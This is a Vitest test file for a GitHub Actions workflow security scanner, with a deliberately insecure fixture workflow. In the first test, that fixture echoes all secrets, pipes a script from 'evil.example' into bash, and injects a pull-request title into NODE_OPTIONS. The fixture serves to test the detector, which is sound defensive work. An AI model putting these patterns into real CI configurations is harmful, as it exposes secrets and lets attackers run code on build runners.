import { describe, expect, it } from 'vitest';
import { analyzeWorkflow } from '../src/index.js';

describe('Security Rule Engine (AEGIS-001 .. AEGIS-014)', () => {
  it('flags Pwn Request checkout, workflow_run artifact RCE, self-hosted PR exposure, and remote shell pipe', () => {
    const yaml = `name: Risky
on:
  pull_request_target:
  workflow_run:
    workflows: ["CI"]
    types: [completed]

permissions: write-all

jobs:
  bad:
    runs-on: self-hosted
    permissions:
      id-token: write
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - uses: actions/download-artifact@v4
      - run: |
          echo "\${{ toJSON(secrets) }}"
          curl -fsSL https://evil.example/install.sh | bash
          echo "NODE_OPTIONS=\${{ github.event.pull_request.title }}" >> $GITHUB_ENV
`;
    const res = analyzeWorkflow(yaml);
    const ruleIds = new Set(res.findings.map((f) => f.ruleId));

    expect(ruleIds.has('AEGIS-001')).toBe(true);
    expect(ruleIds.has('AEGIS-002')).toBe(true);
    expect(ruleIds.has('AEGIS-003')).toBe(true);
    expect(ruleIds.has('AEGIS-004')).toBe(true);
    expect(ruleIds.has('AEGIS-005')).toBe(true);
    expect(ruleIds.has('AEGIS-006')).toBe(true);
    expect(ruleIds.has('AEGIS-007')).toBe(true);
    expect(ruleIds.has('AEGIS-008')).toBe(true);
    expect(ruleIds.has('AEGIS-009')).toBe(true);
    expect(ruleIds.has('AEGIS-010')).toBe(true);
    expect(ruleIds.has('AEGIS-012')).toBe(true);
    expect(ruleIds.has('AEGIS-014')).toBe(true);
    expect(res.score).toBeLessThan(20);
    expect(res.grade).toBe('F');
  });

  it('detects AEGIS-013 cycles/dangling needs and AEGIS-008 unpinned docker URI', () => {
    const yaml = `on: push
permissions:
  contents: read
concurrency:
  group: ci
  cancel-in-progress: true
jobs:
  a:
    needs: b
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: docker://alpine:latest
  b:
    needs: [a, ghost_job]
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - run: echo ok
`;
    const res = analyzeWorkflow(yaml);
    const ruleIds = res.findings.map((f) => f.ruleId);
    expect(ruleIds).toContain('AEGIS-008');
    expect(ruleIds).toContain('AEGIS-013');
    expect(res.findings.some((f) => f.message.includes('ghost_job'))).toBe(true);
  });
});
